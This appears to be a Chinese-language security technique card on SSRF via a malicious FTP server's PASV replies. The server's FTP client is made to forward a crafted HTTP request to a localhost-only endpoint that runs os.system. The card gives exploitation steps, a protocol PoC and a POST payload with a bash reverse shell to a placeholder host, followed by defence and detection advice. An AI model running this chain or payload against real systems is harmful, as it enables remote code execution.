---
id: web-generic-ssrf-ftp-client-pasv-redirect-localhost-shell
title: 恶意 FTP 服务器 PASV 重定向驱动服务端 FTP 客户端 SSRF——RETR 下发载荷后用 STOR 把 HTTP 请求送进 127.0.0.1 仅本地接口
type: scenario
domain: web
path: web/generic/ssrf
technique: ftp-pasv-data-connection-redirect-ssrf
aliases:
- FTP PASV SSRF
- FTP 被动模式 SSRF
- 恶意 FTP 服务器打内网
- FTP bounce SSRF
- STOR 数据连接打 localhost
- ftplib PASV 劫持
tags:
- ssrf
- ftp
- pasv
- localhost
- dns-poisoning
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V839
  verified_at: '2026-11-16T01:42:26+08:00'
  notes: 已对照原文核对：Flask ftpcheck 两次 ftplib 连接、第一次 RETR 下发 POST /shellcheck 请求、第二次 PASV 227 127,0,0,1,35,40(=9000) 经 STOR 送进本机仅 127.0.0.1 可访问的 os.system 接口，与原文假 FTP 脚本一致；两段 PASV 原文均为 127.0.0.1 属本地复现配置，卡内已注明远程需改第一段。已修正版本边界：ftplib 默认忽略 PASV IPv4 地址始于 Python 3.9.3/3.8.9（Python What's New 3.9.3/3.8.9 记载），非 3.11+；原文未标注组件版本，未设 affected_versions；PoC 未本机复跑
---

## 一句话结论

服务端用 FTP 客户端连接攻击者可影响的域名时，攻击者充当 FTP 服务器并用 `227` PASV 应答控制客户端数据连接的目标：先让 RETR 下载一段构造好的 HTTP 请求，再让后续 STOR 把这段内容上传到 `127.0.0.1:<内网端口>`，即可借服务端本机身份访问仅校验来源为 127.0.0.1 的接口（原文 CTF 链中该接口直接 `os.system`，最终 RCE）。

## 原理

- **PASV 由服务器指定数据连接地址**：被动模式下客户端发 `PASV`，服务器在 `227 Entering Passive Mode (h1,h2,h3,h4,p1,p2)` 里给出数据连接的 IP 与端口（端口 = p1×256+p2）。客户端通常照此 `connect`，服务器被攻击者控制时这就是一个任意 `host:port` 的 SSRF 原语。
- **RETR 方向（下发载荷）**：下载时数据连接由客户端发起、服务器发送数据。把 PASV 指向攻击者自己的数据端口，客户端就会收到攻击者准备好的文件内容（原文为 `robots.txt`），随后应用把它保存在内存/临时文件中。
- **STOR 方向（把载荷送进内网）**：上传时客户端通过数据连接发送文件内容。攻击者把第二次连接的 PASV 指向 `127.0.0.1:<web 端口>`，客户端就会把刚下载的字节原样发给目标的本地端口。此时请求的来源地址就是 127.0.0.1，`request.remote_addr == '127.0.0.1'` 这类「仅限本机」校验被满足。
- **为什么需要 DNS**：应用连接的 FTP 域名（原文为 `<token>.ftp.testsweb.xyz`，token 从 /ftpcheck 错误信息泄露）默认解析到真实服务器，攻击者先用 DNS 缓存污染把它解析到自己 IP（见 `pentest-initial-access-dns-record-parsing-injection-cache-poisoning`），才能成为对端 FTP 服务器。
- **原文链**：DNS 污染 → 应用 ftplib 连攻击者假 FTP → 第一次 RETR 下发发往 `/shellcheck` 的 HTTP 请求 → 第二次 STOR 的 PASV 指向 127.0.0.1:9000 → 本机 `/shellcheck` 执行 `os.system` 中的反弹 shell 命令。
- **原文 PoC 是本地复现配置**：假 FTP 服务器与 Flask 同机运行，所以两段 PASV 都写 127.0.0.1；远程复现时第一段应改成攻击者可达 IP（用于下发载荷），第二段保持 127.0.0.1:<目标本机 Web 端口>（用于把载荷打进 localhost）。
- **客户端版本边界**：Python 3.9.3+/3.8.9+ 的 ftplib 默认忽略 PASV 应答中的 IPv4 地址、改用控制连接对端地址（`trust_server_pasv_ipv4_address` 需显式开启才信任应答地址），但仍会使用服务器给出的端口——即本卡把 STOR 数据连接引向 127.0.0.1 的手法在这些版本上默认失效；其他客户端（curl、Java Commons Net、.NET 等）对 PASV 地址的处理不同，利用前需确认目标客户端行为。

## 触发条件

- 服务端会主动连接一个攻击者可影响解析的 FTP 服务（用户可控域名，或可被 DNS 缓存污染/劫持的域名）；
- 客户端使用被动模式，且跟随 PASV 应答中的地址（或至少端口可控）；
- 目标本机存在仅凭来源 IP 127.0.0.1 信任的接口，且该接口能造成实际影响（命令执行、管理操作、无鉴权的内网服务）；
- 攻击者能运行假 FTP 服务器并接收目标的出站连接，能完成登录/命令交互。

## 利用步骤

1. 确认服务端 FTP 连接的目标域名可控或可被污染；原文先访问 `/ftpcheck` 从错误信息中拿到带随机 token 的 FTP 域名。
2. 把该域名解析到攻击者服务器（控制域名，或按 DNS 记录注入卡污染解析器缓存）。
3. 在攻击者服务器上启动假 FTP 服务器，监听目标使用的控制端口，完成 greeting 与登录命令的应答。
4. 第一次数据连接（RETR）：PASV 返回攻击者数据端口，在数据连接上发送构造好的 HTTP 请求（目标 `127.0.0.1:<内部端口>`，请求体为要执行的命令）。
5. 应用把下载内容保存后发起第二次 FTP 连接并 STOR；对 PASV 回复 `227 127,0,0,1,<p1>,<p2>`，客户端即把保存的 HTTP 请求发送到目标本机端口。
6. 本机接口处理请求并执行命令（原文 `/shellcheck` 调 `os.system`），建立反弹 shell；用监听端确认。

## PoC

协议对话（简化，应答码按客户端实际要求调整）：

```text
# 第一次连接：下载载荷，数据连接指向攻击者
C: USER admin              S: 220 ready
C: TYPE I                  S: 200 ok
C: PASV                    S: 227 <attacker>,<p1>,<p2>      ; 攻击者数据端口
C: RETR robots.txt         S: 125 data connection open
                           -> 数据连接下发下面的 HTTP 请求
                           S: 226 transfer complete

# 第二次连接：上传载荷，数据连接指向目标本机
C: PASV                    S: 227 127,0,0,1,35,40           ; 127.0.0.1:9000
C: STOR robots.txt         S: 150 ok
                           -> 客户端把 HTTP 请求发往 127.0.0.1:9000
```

```text
POST /shellcheck HTTP/1.1
Host: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 83

shell=bash -c "bash -i >& /dev/tcp/<shell_ip>/<shell_port> 0>&1"
```

原文用 Twisted 起权威 DNS、用 Python socket 手写假 FTP 服务器；本地复现时停掉 systemd-resolved、把两段 PASV 都指向 127.0.0.1 即可。

## 变体与关联

- **方向变体**：只有 RETR 时可把 PASV 指向内网端口做端口探测/读 banner；只有 STOR 时可把用户上传内容打到内网；主动模式（PORT）由客户端指定地址，攻击面不同。
- **协议变体**：同类「服务器指定数据连接」问题也出现在 TFTP、SMB、部分 RTSP/FTP 网关；核心是客户端信任对端给出的连接参数。
- **关联卡片**：`pentest-initial-access-dns-record-parsing-injection-cache-poisoning`（如何把域名污染到攻击者）、`web-generic-ssrf-curl-redirect-protocol-surface-suffix-whitelist-bypass`（curl 协议面 SSRF）、`web-generic-ssrf-fsockopen-gopher-mysql-raw-protocol`（其他内网协议打点）、`web-generic-ssrf-wget-shorthand-ftp-decimal-ip-secret-path-exfil`（FTP 场景的另一种 SSRF）。
- **边界**：Python 3.9.3+/3.8.9+ ftplib 默认忽略 PASV IPv4 地址（客户端改连控制连接对端地址，仅端口可控）；启用 FTPS 且校验证书、目标域名被固定 IP/allowlist 约束、本机接口有 token 鉴权时，该链会失效。

## 检测与防御

- **代码侧**：不要用服务端 FTP 客户端连接不可信或可被污染的域名；域名解析后固定 IP 并校验，禁止连接私网/回环地址；升级 ftplib 并保持 `trust_server_pasv_ipv4_address=False`；校验 PASV 返回的地址/端口范围。
- **仅本地接口**：不要只校验来源 IP 为 127.0.0.1，改用鉴权 token、Unix socket、独立网络命名空间或本地代理；对命令执行类接口做参数白名单。
- **网络侧**：限制服务器出站协议与端口，禁止访问回环/内网；监控 DNS 解析突变。
- **检测**：FTP 控制连接指向外部主机后紧跟指向 loopback 的数据连接；本机管理接口收到来自本机进程的异常 POST；同一域名解析结果短时间变化；`/etc/hosts` 之外的解析缓存异常。
